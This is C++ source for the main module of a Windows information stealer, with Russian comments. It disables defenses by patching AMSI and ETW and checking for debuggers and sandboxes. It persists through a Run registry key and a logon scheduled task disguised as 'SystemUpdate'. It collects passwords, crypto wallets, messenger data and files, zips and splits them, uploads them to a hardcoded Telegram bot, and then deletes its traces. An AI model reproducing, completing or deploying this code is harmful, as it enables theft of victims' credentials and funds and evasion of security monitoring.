#include <windows.h>
#include <fstream>
#include <string>
#include <vector>
#include <filesystem>
#include "utils.h"
#include "stealth.h"
#include "collectors.h"
#include "zip.h"
#include "exfil.h"

namespace fs = std::filesystem;

static const std::string BOT_TOKEN = "9153429402:AAG1-iC5NtPka3hzOT2ahDaEHSj2gMwUUS8";
static const std::string CHAT_ID   = "8922625837";

// --- Персистентность ---
static void Persist() {
    wchar_t self[MAX_PATH];
    GetModuleFileNameW(nullptr, self, MAX_PATH);

    HKEY hk;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                        0, nullptr, 0, KEY_WRITE, nullptr, &hk, nullptr) == ERROR_SUCCESS) {
        RegSetValueExW(hk, L"SystemUpdate", 0, REG_SZ, (const BYTE*)self,
                       (DWORD)((wcslen(self) + 1) * sizeof(wchar_t)));
        RegCloseKey(hk);
    }

    // + scheduled task
    std::wstring cmd = L"schtasks /Create /TN \"SystemUpdate\" /TR \"" +
                       std::wstring(self) + L"\" /SC ONLOGON /RL HIGHEST /F";
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = {};
    if (CreateProcessW(nullptr, &cmd[0], nullptr, nullptr, FALSE, CREATE_NO_WINDOW,
                       nullptr, nullptr, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 5000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
}

// --- Разбивка по 40 МБ ---
static std::vector<std::wstring> SplitZip(const std::wstring& zipPath, size_t maxBytes = 40 * 1024 * 1024) {
    std::vector<std::wstring> out;
    std::ifstream f(zipPath, std::ios::binary);
    if (!f) return out;

    f.seekg(0, std::ios::end);
    size_t total = (size_t)f.tellg();
    f.seekg(0, std::ios::beg);

    if (total <= maxBytes) {
        out.push_back(zipPath);
        return out;
    }

    size_t part = 0;
    while (total > 0) {
        size_t chunk = (std::min)(total, maxBytes);
        std::vector<char> buf(chunk);
        f.read(buf.data(), (std::streamsize)chunk);

        wchar_t name[MAX_PATH];
        swprintf_s(name, L"%s.%03zu", zipPath.c_str(), part++);
        std::ofstream o(name, std::ios::binary);
        o.write(buf.data(), (std::streamsize)chunk);
        o.close();

        out.push_back(name);
        total -= chunk;
    }
    return out;
}

// --- Категории: собираем, архивируем, шлём ---
static void ProcessCategory(const std::wstring& root, const std::wstring& name, const TgConfig& cfg) {
    fs::path cat = fs::path(root) / name;
    std::error_code ec;
    if (!fs::exists(cat, ec)) return;

    wchar_t zipPath[MAX_PATH];
    swprintf_s(zipPath, L"%s\\%s.zip", root.c_str(), name.c_str());

    if (!ZipDirectory(cat.wstring(), zipPath)) return;

    auto parts = SplitZip(zipPath);
    for (size_t i = 0; i < parts.size(); i++) {
        std::string caption = WideToUtf8(name) + " (" + std::to_string(i + 1) + "/" + std::to_string(parts.size()) + ")";
        SendDocument(cfg, parts[i], caption);
        ::Sleep(2000);
    }
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    // 1. Анти-анализ
    if (IsDebuggerPresent_()) return 0;
    SleepObf();              // песочница
    if (!CheckProcesses()) return 0;
    PatchETW();
    PatchAMSI();

    // 2. Персистентность
    Persist();

    // 3. Сбор
    DumpResult dump = CollectAll();

    // 4. Конфиг
    TgConfig cfg{ BOT_TOKEN, CHAT_ID };

    // 5. Отправка по категориям
    ProcessCategory(dump.rootDir, L"passwords", cfg);
    ProcessCategory(dump.rootDir, L"crypto", cfg);
    ProcessCategory(dump.rootDir, L"messengers", cfg);
    ProcessCategory(dump.rootDir, L"files", cfg);

    // system.txt отдельно
    fs::path sys = fs::path(dump.rootDir) / L"system.txt";
    if (fs::exists(sys)) SendDocument(cfg, sys.wstring(), "system");

    // 6. Чистка
    std::error_code ec;
    fs::remove_all(dump.rootDir, ec);

    return 0;
}
